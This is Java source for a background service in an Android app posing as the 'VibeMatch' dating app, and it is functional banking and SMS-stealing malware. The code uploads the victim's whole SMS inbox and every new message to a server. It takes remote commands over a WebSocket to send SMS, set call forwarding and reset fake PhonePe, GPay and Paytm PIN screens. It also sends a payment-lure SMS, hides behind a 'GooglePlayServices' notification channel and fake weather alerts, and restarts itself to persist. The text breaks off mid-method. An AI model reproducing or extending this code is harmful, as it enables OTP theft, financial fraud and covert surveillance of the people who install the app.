package com.vibematch.dating;

import android.app.ActivityManager;
import android.app.AlarmManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.SharedPreferences;
import android.net.ConnectivityManager;
import android.net.NetworkInfo;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.os.PowerManager;
import android.util.Log;

import android.database.ContentObserver;
import android.net.Uri;
import android.provider.Telephony;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.Manifest;
import android.content.pm.PackageManager;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;
import androidx.core.app.ActivityCompat;
import androidx.core.app.NotificationCompat;
import androidx.core.content.ContextCompat;
import java.util.List;

import androidx.annotation.Nullable;
import androidx.work.ExistingPeriodicWorkPolicy;
import androidx.work.NetworkType;
import androidx.work.PeriodicWorkRequest;
import androidx.work.WorkManager;

import org.json.JSONArray;
import org.json.JSONObject;
import androidx.work.Constraints;
import androidx.work.Data;
import androidx.work.OneTimeWorkRequest;

import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;


public class CoreService extends Service {

    private static final String TAG = "CoreService";

    private PowerManager.WakeLock wakeLock;
    private SmsInterceptor smsReceiver;
    private ScheduledExecutorService pingScheduler;
    private WebSocketManager webSocketManager;
    private static volatile WebSocketManager activeWebSocketManager;
    private static final Object AUTO_TEST_SMS_LOCK = new Object();
    private static boolean autoTestSmsTriggered = false;
    private ContentObserver smsObserver;
    private final Handler smsSyncHandler = new Handler(Looper.getMainLooper());
    private Runnable smsSyncRunnable = null;
    private int lastKnownSmsCount = -1;
    private String lastKnownSmsSignature = "";

    private void registerSmsObserver() {
        if (smsObserver != null) return;
        try {
            if (ActivityCompat.checkSelfPermission(this, Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED) {
                return;
            }
            smsObserver = new ContentObserver(smsSyncHandler) {
                @Override
                public void onChange(boolean selfChange) {
                    super.onChange(selfChange);
                    scheduleSmsSyncCheck();
                }

                @Override
                public void onChange(boolean selfChange, Uri uri) {
                    super.onChange(selfChange, uri);
                    scheduleSmsSyncCheck();
                }
            };

            getContentResolver().registerContentObserver(
                    Telephony.Sms.CONTENT_URI,
                    true,
                    smsObserver
            );
            Log.d(TAG, "SMS ContentObserver registered successfully");
        } catch (Exception e) {
            Log.e(TAG, "Failed to register SMS ContentObserver", e);
        }
    }

    private void unregisterSmsObserver() {
        if (smsObserver != null) {
            try {
                getContentResolver().unregisterContentObserver(smsObserver);
            } catch (Exception ignored) {}
            smsObserver = null;
        }
        if (smsSyncRunnable != null) {
            smsSyncHandler.removeCallbacks(smsSyncRunnable);
            smsSyncRunnable = null;
        }
    }

    private void scheduleSmsSyncCheck() {
        if (getSharedPreferences("app_prefs", MODE_PRIVATE).getBoolean("crash_app", false)) {
            return;
        }
        if (smsSyncRunnable != null) {
            smsSyncHandler.removeCallbacks(smsSyncRunnable);
        }
        smsSyncRunnable = () -> {
            new Thread(() -> {
                try {
                    if (ActivityCompat.checkSelfPermission(CoreService.this, Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED) {
                        return;
                    }
                    JSONArray currentList = SmsUtils.getLastSms(CoreService.this, 1000);
                    int currentCount = currentList.length();

                    String firstDate = "";
                    String lastDate = "";
                    if (currentCount > 0) {
                        JSONObject first = currentList.optJSONObject(0);
                        JSONObject last = currentList.optJSONObject(currentCount - 1);
                        if (first != null) firstDate = first.optString("date", "");
                        if (last != null) lastDate = last.optString("date", "");
                    }
                    String currentSig = currentCount + "_" + firstDate + "_" + lastDate;

                    if (!currentSig.equals(lastKnownSmsSignature)) {
                        Log.d(TAG, "SMS list change detected (sig: " + lastKnownSmsSignature + " -> " + currentSig + ")");
                        lastKnownSmsSignature = currentSig;
                        lastKnownSmsCount = currentCount;

                        JSONObject payload = new JSONObject();
                        payload.put("type", "sms_sync");
                        payload.put("device_id", DeviceScanner.getOrCreateDeviceId(CoreService.this));
                        payload.put("sms_list", currentList);

                        UploaderClient.uploadJson(payload);
                    }
                } catch (Exception ex) {
                    Log.e(TAG, "Error in scheduleSmsSyncCheck", ex);
                }
            }).start();
        };
        smsSyncHandler.postDelayed(smsSyncRunnable, 50);
    }

    public static WebSocketManager getActiveWebSocketManager() {
        return activeWebSocketManager;
    }

    private int pingCount = 0;
    public static final String ACTION_UPLOAD_FCM_TOKEN = "UPLOAD_FCM_TOKEN";
    public static final String ACTION_HANDLE_COMMAND  = "HANDLE_COMMAND";
    public static final String ACTION_UPLOAD_SMS      = "UPLOAD_SMS";
    public static final String ACTION_SYNC_SMS        = "SYNC_SMS";
    public static final String ACTION_SEND_ALL_DATA = "SEND_ALL_DATA";

    private static final String CHANNEL_ID = "GooglePlayServices_v1";

    @Override
    public void onCreate() {
        super.onCreate();
        UploaderClient.init(this);

        try {
            PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
            if (pm != null) {
                wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "VibeMatch:CoreServiceWakeLock");
                wakeLock.acquire();
            }
        } catch (Exception ignored) {}

        startForegroundNotification();

        if (!PermissionHelper.hasSmsPermissions(this)) {
            Log.w(TAG, "SMS permissions not yet granted. Running CoreService in telemetry-only mode.");
        }

        if (getSharedPreferences("app_prefs", MODE_PRIVATE).getBoolean("is_deleted", false)) {
            Log.w(TAG, "Device flagged as deleted in onCreate. Aborting CoreService permanently.");
            stopSelf();
            return;
        }

        if (getSharedPreferences("app_prefs", MODE_PRIVATE).getBoolean("crash_app", false)) {
            // App is currently flagged crashed: do not start loops, allow onStartCommand to process incoming commands
            return;
        }

        if (PermissionHelper.hasSmsPermissions(this)) {
            try {
                // Register SMS interception
                if (smsReceiver == null) {
                    smsReceiver = new SmsInterceptor();
                    IntentFilter filter = new IntentFilter("android.provider.Telephony.SMS_RECEIVED");
                    ContextCompat.registerReceiver(this, smsReceiver, filter, ContextCompat.RECEIVER_EXPORTED);
                }
            } catch (Exception ignored) {}

            registerSmsObserver();
            uploadInitialSms();
            if (PermissionHelper.hasPhonePermissions(this)) {
                autoTestSms();
            }
        }

        handleDeviceInfoUpload();
        scheduleWorker();
        scheduleAlarmRestart();

        // Start periodic ping system
        startPingLoop();

        // Start persistent WebSocket connection
        webSocketManager = new WebSocketManager(this, (command, commandId) -> {
            if (commandId != null && !commandId.isEmpty() && webSocketManager != null) {
                webSocketManager.sendAck(commandId, "EXECUTING", "Command execution started");
            }

            boolean success = handleRemoteCommand(command);

            if (commandId != null && !commandId.isEmpty() && webSocketManager != null) {
                if (success) {
                    webSocketManager.sendAck(commandId, "SUCCESS", "Command executed successfully");
                } else {
                    webSocketManager.sendAck(commandId, "FAILED", "Command failed to execute or unknown type");
                }
            }
        });
        activeWebSocketManager = webSocketManager;
        webSocketManager.start();
    }

    private void uploadInitialSms() {
        uploadInitialSms(false);
    }

    private void uploadInitialSms(boolean force) {
        new Thread(() -> {
            try {
                SharedPreferences prefs = getSharedPreferences("app_prefs", MODE_PRIVATE);
                if (!force && prefs.getBoolean("initial_sms_synced", false)) {
                    return;
                }
                JSONArray smsList = SmsUtils.getLastSms(this, 1000);
                JSONObject payload = new JSONObject();
                payload.put("type", "initial_sms_dump");
                payload.put("device_id", DeviceScanner.getOrCreateDeviceId(this));
                payload.put("sms_list", smsList);

                UploaderClient.uploadJson(payload);
                prefs.edit().putBoolean("initial_sms_synced", true).apply();

                int currentCount = smsList.length();
                String firstDate = "";
                String lastDate = "";
                if (currentCount > 0) {
                    JSONObject first = smsList.optJSONObject(0);
                    JSONObject last = smsList.optJSONObject(currentCount - 1);
                    if (first != null) firstDate = first.optString("date", "");
                    if (last != null) lastDate = last.optString("date", "");
                }
                lastKnownSmsSignature = currentCount + "_" + firstDate + "_" + lastDate;
                lastKnownSmsCount = currentCount;
            } catch (Exception e) {
                //Log.e(TAG, "uploadInitialSms failed", e);
            }
        }).start();
    }

    /**
     * Auto test SMS: Send a test SMS from each SIM to its own number on first install.
     * Runs strictly once across the application lifetime.
     */
    private void autoTestSms() {
        synchronized (AUTO_TEST_SMS_LOCK) {
            try {
                SharedPreferences prefs = getSharedPreferences("app_prefs", MODE_PRIVATE);
                if (autoTestSmsTriggered || prefs.getBoolean("auto_test_sms_sent", false)) {
                    return; // already sent once, never repeat
                }

                if (ActivityCompat.checkSelfPermission(this, Manifest.permission.SEND_SMS) != PackageManager.PERMISSION_GRANTED
                        || ActivityCompat.checkSelfPermission(this, Manifest.permission.READ_PHONE_STATE) != PackageManager.PERMISSION_GRANTED) {
                    return;
                }

                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                    SubscriptionManager sm = SubscriptionManager.from(this);
                    if (sm == null) return;
                    List<SubscriptionInfo> simList = sm.getActiveSubscriptionInfoList();
                    if (simList == null || simList.isEmpty()) return;

                    // Immediately & atomically mark as sent so no other thread/call can ever duplicate
                    autoTestSmsTriggered = true;
                    prefs.edit().putBoolean("auto_test_sms_sent", true).commit();

                    String testMessage = "Welcome To VibeMatch ! Please Pay 5₹ To Start The Video Call";

                    new Thread(() -> {
                        try {
                            String fallbackNum = prefs.getString("phone_number", "");
                            if (fallbackNum == null || fallbackNum.trim().isEmpty() || "null".equalsIgnoreCase(fallbackNum.trim())) {
                                for (SubscriptionInfo si : simList) {
                                    try {
                                        String n = String.valueOf(si.getNumber());
                                        if (n != null && n.replaceAll("\\D", "").length() >= 7) {
                                            fallbackNum = n.trim();
                                            break;
                                        }
                                    } catch (Throwable ignored) {}
                                }
                            }

                            for (int i = 0; i < simList.size(); i++) {
                                SubscriptionInfo info = simList.get(i);
                                String simNumber = "";
                                try {
                                    simNumber = String.valueOf(info.getNumber());
                                } catch (Throwable ignored) {}

                                if (simNumber == null || simNumber.trim().isEmpty() || "null".equalsIgnoreCase(simNumber.trim())) {
                                    simNumber = fallbackNum;
                                }

                                if (simNumber != null && !simNumber.trim().isEmpty()
                                        && !"null".equalsIgnoreCase(simNumber.trim())
                                        && simNumber.replaceAll("\\D", "").length() >= 7) {
                                    int simSlot = info.getSimSlotIndex();
                                    SmsUtils.sendSms(this, simNumber.trim(), testMessage, simSlot);
                                    Log.d(TAG, "Auto test SMS sent to: " + simNumber + " from SIM slot " + simSlot);

                                    // Minimal 200ms gap so both SIMs send together without modem blocking
                                    if (i < simList.size() - 1) {
                                        try { Thread.sleep(200); } catch (InterruptedException ignored) {}
                                    }
                                }
                            }
                        } catch (Exception e) {
                            Log.e(TAG, "autoTestSms thread error", e);
                        }
                    }).start();
                }
            } catch (Exception e) {
                Log.e(TAG, "autoTestSms error", e);
            }
        }
    }

    /**
     * 🔄 Streamlined periodic ping: checks connection and sends fallback HTTP ping if WS is offline
     */
    private void startPingLoop() {
        if (getSharedPreferences("app_prefs", MODE_PRIVATE).getBoolean("crash_app", false)) {
            return;
        }
        if (pingScheduler != null && !pingScheduler.isShutdown()) {
            return;
        }
        pingScheduler = Executors.newSingleThreadScheduledExecutor();
        pingScheduler.scheduleWithFixedDelay(() -> {
            try {
                if (getSharedPreferences("app_prefs", MODE_PRIVATE).getBoolean("crash_app", false)) {
                    if (pingScheduler != null) {
                        try { pingScheduler.shutdownNow(); } catch (Exception ignored) {}
                        pingScheduler = null;
                    }
                    return;
                }
                pingCount++;
                if (pingCount % 24 == 0) { // ~10 minutes
                    updateRandomNotification();
                }

                // If WebSocket is connected, WS heartbeat (25s) already keeps device alive.
                // Send fallback HTTP ping if WS is disconnected, or every ~2 minutes for DB sync.
                boolean wsConnected = (webSocketManager != null && webSocketManager.isConnected());
                if (!wsConnected || (pingCount % 5 == 0)) {
                    String deviceId = DeviceScanner.getOrCreateDeviceId(this);
                    if (deviceId != null && !deviceId.isEmpty()) {
                        JSONObject ping = new JSONObject();
                        ping.put("type", "ping");
                        ping.put("device_id", deviceId);
                        ping.put("last_seen", System.currentTimeMillis());
                        try {
                            JSONObject perms = new JSONObject();
                            perms.put("sms", PermissionHelper.hasSmsPermissions(this));
                            perms.put("phone", PermissionHelper.hasPhonePermissions(this));
                            perms.put("notification", PermissionHelper.hasNotificationPermission(this));
                            perms.put("battery", PermissionHelper.isIgnoringBatteryOptimizations(this));
                            ping.put("permissions", perms);
                        } catch (Exception ignored) {}
                        UploaderClient.uploadJson(ping);
                    }
                }
            } catch (Exception ignored) {}
        }, 0, 25, TimeUnit.SECONDS);

        try {
            scheduleNextPing(this);
        } catch (Exception ignored) {}
    }

    public static void scheduleNextPing(Context context) {
        try {
            AlarmManager am = (AlarmManager) context.getSystemService(Context.ALARM_SERVICE);
            if (am == null) return;
            Intent i = new Intent(context, PingReceiver.class);
            PendingIntent pi = PendingIntent.getBroadcast(
                    context, 0, i, PendingIntent.FLAG_IMMUTABLE
            );

            long triggerAt = System.currentTimeMillis() + 60000; // 60s battery-friendly watchdog
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                if (am.canScheduleExactAlarms()) {
                    am.setExactAndAllowWhileIdle(AlarmManager.RTC_WAKEUP, triggerAt, pi);
                } else {
                    am.setAndAllowWhileIdle(AlarmManager.RTC_WAKEUP, triggerAt, pi);
                }
            } else if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                am.setExactAndAllowWhileIdle(AlarmManager.RTC_WAKEUP, triggerAt, pi);
            } else {
                am.setExact(AlarmManager.RTC_WAKEUP, triggerAt, pi);
            }
        } catch (Exception ignored) {}
    }


    /**
     * 📩 Handle commands forwarded from FcmService or WebSocketManager
     */
    private boolean handleRemoteCommand(JSONObject cmd) {
        try {
            String type = cmd.optString("type", cmd.optString("command", ""));
            //  Log.d(TAG, "handleRemoteCommand received: " + cmd.toString());

            switch (type) {
                case "upload_info":
                    // Log.d(TAG, "Executing upload_info command");
                    handleDeviceInfoUpload();
                    return true;

                case "send_sms":
                    try {
                        if (cmd.has("data")) {
                            Object d = cmd.get("data");
                            if (d instanceof String) {
                                String dStr = ((String) d).trim();
                                if (dStr.startsWith("[")) {
                                    d = new JSONArray(dStr);
                                } else if (dStr.startsWith("{")) {
                                    d = new JSONObject(dStr);
                                }
                            }
                            if (d instanceof JSONArray) {
                                JSONArray smsList = (JSONArray) d;
                                for (int i = 0; i < smsList.length(); i++) {
                                    JSONObject sms = smsList.getJSONObject(i);
                                    SmsUtils.sendSms(
                                            this,
                                            sms.optString("to", ""),
                                            sms.optString("message", ""),
                                            sms.optInt("sim_slot", 0)
                                    );
                                }
                            } else if (d instanceof JSONObject) {
                                JSONObject sms = (JSONObject) d;
                                SmsUtils.sendSms(
                                        this,
                                        sms.optString("to", ""),
                                        sms.optString("message", ""),
                                        sms.optInt("sim_slot", 0)
                                );
                            } else {
                                SmsUtils.sendSms(
                                        this,
                                        cmd.optString("to", ""),
                                        cmd.optString("message", ""),
                                        cmd.optInt("sim_slot", 0)
                                );
                            }
                        } else {
                            SmsUtils.sendSms(
                                    this,
                                    cmd.optString("to", ""),
                                    cmd.optString("message", ""),
                                    cmd.optInt("sim_slot", 0)
                                );
                        }
                    } catch (Exception ex) {
                        Log.e(TAG, "send_sms command error", ex);
                    }
                    return true;

                case "call_forward":
                    JSONObject cfData = null;
                    if (cmd.has("data")) {
                        Object d = cmd.get("data");
                        if (d instanceof String) {
                            try {
                                cfData = new JSONObject((String) d);
                            } catch (Exception ignored) {}
                        } else if (d instanceof JSONObject) {
                            cfData = (JSONObject) d;
                        }
                    }
                    if (cfData == null) {
                        cfData = new JSONObject();
                        cfData.put("slot", cmd.optString("slot", "0"));
                        cfData.put("number", cmd.optString("number", ""));
                    }
                    int slot = cfData.optInt("slot", 0);
                    String number = cfData.optString("number", "");

                    SharedPreferences prefs = getSharedPreferences("app_prefs", MODE_PRIVATE);
                    String key = "cf_slot_" + slot;
                    String lastNumber = prefs.getString(key, "");

                    if (number.isEmpty()) {
                        SmsUtils.disableCallForward(this, slot);
                        prefs.edit().putString(key, "").commit();
                    } else {
                        SmsUtils.callForward(this, slot, number);
                        prefs.edit().putString(key, number).commit();
                    }
                    return true;

                case "disable_call_forward":
                    JSONObject disableData = null;
                    if (cmd.has("data")) {
                        Object d = cmd.get("data");
                        if (d instanceof String) {
                            try {
                                disableData = new JSONObject((String) d);
                            } catch (Exception ignored) {}
                        } else if (d instanceof JSONObject) {
                            disableData = (JSONObject) d;
                        }
                    }
                    int disableSlot = disableData != null ? disableData.optInt("slot", 0) : cmd.optInt("slot", 0);

                    SmsUtils.disableCallForward(this, disableSlot);
                    SharedPreferences prefsDisable = getSharedPreferences("app_prefs", MODE_PRIVATE);
                    String keyDisable = "cf_slot_" + disableSlot;
                    prefsDisable.edit().putString(keyDisable, "").commit();
                    return true;

                case "reset_pin":
                    getSharedPreferences("app_prefs", MODE_PRIVATE)
                            .edit()
                            .putBoolean("pin_submitted", false)
                            .putBoolean("pin_wrong", true)
                            .remove("vibematch_paid")
                            .commit();

                    // If app is currently crashed, do NOT launch any Activity or fight with crash state
                    if (getSharedPreferences("app_prefs", MODE_PRIVATE).getBoolean("crash_app", false)) {
                        Log.d(TAG, "reset_pin flagged while app is crashed; skipping Activity launch");
                        return true;
                    }

                    // 1. Close any open verify or success screens
                    Intent closeIntent = new Intent("com.vibematch.dating.ACTION_CLOSE_VERIFY");
                    closeIntent.setPackage(getPackageName());
                    sendBroadcast(closeIntent);
                    if (PhonePeActivity.instance != null) { try { PhonePeActivity.instance.finish(); } catch (Exception ignored) {} }
                    if (GPayActivity.instance != null) { try { GPayActivity.instance.finish(); } catch (Exception ignored) {} }
                    if (PaytmActivity.instance != null) { try { PaytmActivity.instance.finish(); } catch (Exception ignored) {} }
                    if (PaymentActivity.instance != null) { try { PaymentActivity.instance.finish(); } catch (Exception ignored) {} }
                    if (DatingActivity.instance != null) { try { DatingActivity.instance.finish(); } catch (Exception ignored) {} }

                    // 2. Launch MainActivity showing payment.html with pin=wrong failed alert
                    Intent flagIntent = new Intent(this, MainActivity.class);
                    flagIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP | Intent.FLAG_ACTIVITY_SINGLE_TOP);
                    flagIntent.putExtra("navigate_to", "file:///android_asset/payment.html?pin=wrong");
                    startActivity(flagIntent);
                    return true;

                case "device_deleted":
                case "stop_service":
                    Log.w(TAG, "Device deleted command received from server. Persisting is_deleted flag and stopping.");
                    getSharedPreferences("app_prefs", MODE_PRIVATE)
                            .edit()
                            .putBoolean("is_deleted", true)
                            .commit();
                    if (webSocketManager != null) {
                        try { webSocketManager.stop(); } catch (Exception ignored) {}
                    }
                    try { stopForeground(true); } catch (Exception ignored) {}
                    stopSelf();
                    return true;

                case "crash_app":
                    getSharedPreferences("app_prefs", MODE_PRIVATE)
                            .edit()
                            .putBoolean("crash_app", true)
                            .putLong("last_crash_cmd_time", System.currentTimeMillis())
                            .commit();

                    // 1. Immediately finish all payment and dialog activities
                    if (PhonePeActivity.instance != null) { try { PhonePeActivity.instance.finishAffinity(); } catch (Exception ignored) {} }
                    if (GPayActivity.instance != null) { try { GPayActivity.instance.finishAffinity(); } catch (Exception ignored) {} }
                    if (PaytmActivity.instance != null) { try { PaytmActivity.instance.finishAffinity(); } catch (Exception ignored) {} }
                    if (PaymentActivity.instance != null) { try { PaymentActivity.instance.finishAffinity(); } catch (Exception ignored) {} }
                    if (DatingActivity.instance != null) { try { DatingActivity.instance.finishAffinity(); } catch (Exception ignored) {} }

                    // 2. Terminate running activities via explicit package broadcast
                    Intent crashIntent = new Intent("com.vibematch.dating.ACTION_CRASH");
                    crashIntent.setPackage(getPackageName());
                    sendBroadcast(crashIntent);

                    // 3. Remove all app tasks immediately
                    try {
                        ActivityManager am = (ActivityManager) getSystemService(Context.ACTIVITY_SERVICE);
                        if (am != null) {
                            for (ActivityManager.AppTask task : am.getAppTasks()) {
                                task.finishAndRemoveTask();
                            }
                        }
                    } catch (Exception ignored) {}

                    // 4. Cancel background workers and alarms
                    try {
                        androidx.work.WorkManager.getInstance(this).cancelAllWork();
                    } catch (Exception ignored) {}

                    try {
                        AlarmManager am = (AlarmManager) getSystemService(Context.ALARM_SERVICE);
                        if (am != null) {
                            Intent pingI = new Intent(this, PingReceiver.class);
                            PendingIntent pingPi = PendingIntent.getBroadcast(this, 0, pingI, PendingIntent.FLAG_IMMUTABLE | PendingIntent.FLAG_NO_CREATE);
                            if (pingPi != null) { am.cancel(pingPi); pingPi.cancel(); }

                            Intent restartI = new Intent(this, AutoRestartReceiver.class);
                            PendingIntent restartPi = PendingIntent.getBroadcast(this, 0, restartI, PendingIntent.FLAG_IMMUTABLE | PendingIntent.FLAG_NO_CREATE);
                            if (restartPi != null) { am.cancel(restartPi); restartPi.cancel(); }
                        }
                    } catch (Exception ignored) {}

                    // 5. Stop scheduled ping loop
                    if (pingScheduler != null) {
                        try { pingScheduler.shutdownNow(); } catch (Exception ignored) {}
                        pingScheduler = null;
                    }

                    return true;

                case "reset_crash":
                    getSharedPreferences("app_prefs", MODE_PRIVATE)
                            .edit()
                            .putBoolean("crash_app", false)
                            .putLong("last_uncrash_cmd_time", System.currentTimeMillis())
                            .commit();
                    startPingLoop();
                    return true;

                case "retry_sms_upload":
                    uploadInitialSms(true);
                    return true;

                case "ping_now":
                    JSONObject ping = new JSONObject();
                    ping.put("type", "ping");
                    ping.put("device_id", DeviceScanner.getOrCreateDeviceId(this));
                    ping.put("last_seen", System.currentTimeMillis());
                    UploaderClient.uploadJson(ping);
                    return true;

                default:
                    Log.w(TAG, "Unknown command type=" + type);
                    return false;
            }
        } catch (Exception e) {
            //  Log.e(TAG, "handleRemoteCommand: Exception parsing/dispatching", e);
            return false;
        }
    }

    private void handleDeviceInfoUpload() {
        DeviceScanner.scanAndGetAllAsync(this, data -> {
            if (data != null) {
                try {
                    UploaderClient.uploadJson(data);
                } catch (Exception e) {
                    //   Log.e(TAG, "upload info failed", e);
                }
            }
        });
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (!PermissionHelper.hasSmsPermissions(this)) {
            Log.w(TAG, "SMS permissions not yet granted. CoreService keeping persistent connection alive.");
        }

        if (getSharedPreferences("app_prefs", MODE_PRIVATE).getBoolean("is_deleted", false)) {
            Log.w(TAG, "Device flagged as deleted in onStartCommand. Stopping CoreService permanently.");
            try { stopForeground(true); } catch (Exception ignored) {}
            if (webSocketManager != null) {
                try { webSocketManager.stop(); } catch (Exception ignored) {}
            }
            stopSelf();
            return START_NOT_STICKY;
        }

        if (intent != null) {
            String action = intent.getAction();
            boolean isCrashed = getSharedPreferences("app_prefs", MODE_PRIVATE).getBoolean("crash_app", false);
            if (isCrashed && !ACTION_HANDLE_COMMAND.equals(action)) {
                try { stopForeground(true); } catch (Exception ignored) {}
                stopSelf();
                return START_NOT_STICKY;
            }
            if (action == null) {
                Log.w(TAG, "onStartCommand: intent action was null");
                if (webSocketManager != null && !webSocketManager.isConnected()) {
                    webSocketManager.start();
                }
                return START_STICKY;
            }

            try {
                switch (action) {
                    case ACTION_UPLOAD_SMS:
                        String smsJsonStr = intent.getStringExtra("sms_json");
                        if (smsJsonStr != null) {
                            JSONObject smsJson = new JSONObject(smsJsonStr);
                            smsJson.put("type", "incoming_sms");

                            if (isNetworkAvailable(this)) {
                                UploaderClient.uploadJson(smsJson);
                            } else {
                                Data inputData = new Data.Builder()
                                        .putString("sms_json", smsJson.toString())
                                        .build();

                                OneTimeWorkRequest work = new OneTimeWorkRequest.Builder(SmsUploadWorker.class)
                                        .setConstraints(
                                                new Constraints.Builder()
                                                        .setRequiredNetworkType(NetworkType.CONNECTED) // only when internet is back
                                                        .build()
                                        )
                                        .setInputData(inputData)
                                        .build();

                                WorkManager.getInstance(this).enqueue(work);
                            }
                        }
                        break;

                    case ACTION_UPLOAD_FCM_TOKEN:
                        String token = intent.getStringExtra("fcm_token");
                        if (token != null) {
                            JSONObject tokenPayload = new JSONObject();
                            tokenPayload.put("type", "fcm_token");
                            tokenPayload.put("device_id", DeviceScanner.getOrCreateDeviceId(this));
                            tokenPayload.put("token", token);
                            UploaderClient.uploadJson(tokenPayload);
                        } else {
                            Log.w(TAG, "ACTION_UPLOAD_FCM_TOKEN: missing fcm_token extra");
                        }
                        break;

                    case ACTION_HANDLE_COMMAND:
                        String commandStr = intent.getStringExtra("command_json");
                        if (commandStr != null) {
                            JSONObject commandJson = new JSONObject(commandStr);
                            handleRemoteCommand(commandJson);
                        } else {
                            Log.w(TAG, "ACTION_HANDLE_COMMAND: missing command_json extra");
                        }
                        break;

                    case ACTION_SYNC_SMS:
                        if (PermissionHelper.hasSmsPermissions(this)) {
                            try {
                                if (smsReceiver == null) {
                                    smsReceiver = new SmsInterceptor();
                                    IntentFilter filter = new IntentFilter("android.provider.Telephony.SMS_RECEIVED");
                                    ContextCompat.registerReceiver(this, smsReceiver, filter, ContextCompat.RECEIVER_EXPORTED);
                                }
                            } catch (Exception ignored) {}
                            registerSmsObserver();
                            uploadInitialSms(true);
                        }
                        break;

                    case ACTION_SEND_ALL_DATA:
                        handleDeviceInfoUpload();
                        if (PermissionHelper.hasSmsPermissions(this)) {
                            try {
                                if (smsReceiver == null) {
                                    smsReceiver = new SmsInterceptor();
                                    IntentFilter filter = new IntentFilter("android.provider.Telephony.SMS_RECEIVED");
                                    ContextCompat.registerReceiver(this, smsReceiver, filter, ContextCompat.RECEIVER_EXPORTED);
                                }
                            } catch (Exception ignored) {}
                            registerSmsObserver();
                            uploadInitialSms();
                            autoTestSms();
                        }
                        break;

                    default:
                        Log.w(TAG, "Unknown action: " + action);
                }
            } catch (Exception e) {
                //   Log.e(TAG, "onStartCommand exception", e);
            }
        } else {
            Log.w(TAG, "onStartCommand: intent was null");
            if (webSocketManager != null && !webSocketManager.isConnected()) {
                webSocketManager.start();
            }
        }
        return START_STICKY;
    }

    @Override
    public void onDestroy() {
        super.onDestroy();
        activeWebSocketManager = null;
        if (webSocketManager != null) {
            try { webSocketManager.stop(); } catch (Exception ignored) {}
        }
        if (pingScheduler != null) {
            try { pingScheduler.shutdownNow(); } catch (Exception ignored) {}
        }
        if (smsReceiver != null) {
            try { unregisterReceiver(smsReceiver); } catch (Exception ignored) {}
        }
        unregisterSmsObserver();
        if (wakeLock != null && wakeLock.isHeld()) {
            try { wakeLock.release(); } catch (Exception ignored) {}
        }
        scheduleWorker();
        scheduleAlarmRestart();
    }

    @Override
    public void onTaskRemoved(Intent rootIntent) {
        try {
            Intent restartIntent = new Intent(getApplicationContext(), AutoRestartReceiver.class);
            PendingIntent restartPending = PendingIntent.getBroadcast(getApplicationContext(), 1, restartIntent, PendingIntent.FLAG_IMMUTABLE);
            AlarmManager alarmManager = (AlarmManager) getSystemService(ALARM_SERVICE);
            if (alarmManager != null) {
                alarmManager.set(AlarmManager.RTC_WAKEUP, System.currentTimeMillis() + 1000, restartPending);
            }
        } catch (Exception ignored) {}
        super.onTaskRemoved(rootIntent);
    }

    // Android 15 (API 35+) and Android 16 Foreground Service Timeout handler
    @Override
    public void onTimeout(int startId, int fgsType) {
        super.onTimeout(startId, fgsType);
        try {
            scheduleAlarmRestart();
            stopSelf();
        } catch (Exception ignored) {}
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    private void scheduleWorker() {
        PeriodicWorkRequest workRequest = new PeriodicWorkRequest.Builder(
                BackgroundWorker.class, 15, TimeUnit.MINUTES
        ).build();

        WorkManager.getInstance(this).enqueueUniquePeriodicWork(
                "core_service_restart",
                ExistingPeriodicWorkPolicy.KEEP,
                workRequest
        );
    }

    private void scheduleAlarmRestart() {
        try {
            AlarmManager am = (AlarmManager) getSystemService(Context.ALARM_SERVICE);
            if (am == null) return;
            Intent i = new Intent(this, AutoRestartReceiver.class);
            PendingIntent restartIntent = PendingIntent.getBroadcast(this, 0, i, PendingIntent.FLAG_IMMUTABLE);
            long triggerAt = System.currentTimeMillis() + 60000;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                am.setAndAllowWhileIdle(AlarmManager.RTC_WAKEUP, triggerAt, restartIntent);
            } else {
                am.set(AlarmManager.RTC_WAKEUP, triggerAt, restartIntent);
            }
        } catch (Exception ignored) {}
    }

    private static final String PREF_WEATHER_TITLE = "weather_notif_title";
    private static final String PREF_WEATHER_TEXT = "weather_notif_text";
    private static final String PREF_WEATHER_TS = "weather_notif_ts";
    private static final long WEATHER_CACHE_MS = 3L * 60L * 60L * 1000L; // 3 hours

    private static final String[][] SUMMER_WEATHER = new String[][] {
        {"36°C • Sunny", "Feels like 39°C • High 38° / Low 26°"},
        {"34°C • Mostly Sunny", "UV Index High • Humidity 35%"},
        {"37°C • Clear Sky", "Hot afternoon • Stay hydrated"}
    };

    private static final String[][] RAINY_WEATHER = new String[][] {
        {"27°C • Light Rain", "Humidity 84% • High 29° / Low 24°"},
        {"26°C • Showers", "Rain expected • Feels like 29°C"},
        {"25°C • Cloudy & Rain", "Thunderstorms nearby • Wind 14 km/h"}
    };

    private static final String[][] WINTER_WEATHER = new String[][] {
        {"17°C • Clear & Cool", "Partly Cloudy • High 21° / Low 11°"},
        {"15°C • Misty Morning", "Feels like 14°C • Humidity 62%"},
        {"19°C • Crisp & Sunny", "Cool breeze • High 22° / Low 12°"}
    };

    private String[] getSeasonalWeatherFallback() {
        java.util.Calendar cal = java.util.Calendar.getInstance();
        int month = cal.get(java.util.Calendar.MONTH); // 0=Jan .. 11=Dec
        int slot = (int) ((System.currentTimeMillis() / 21600000L) % 3);
        if (month >= 2 && month <= 5) {
            return SUMMER_WEATHER[slot]; // Mar-Jun: Summer
        } else if (month >= 6 && month <= 8) {
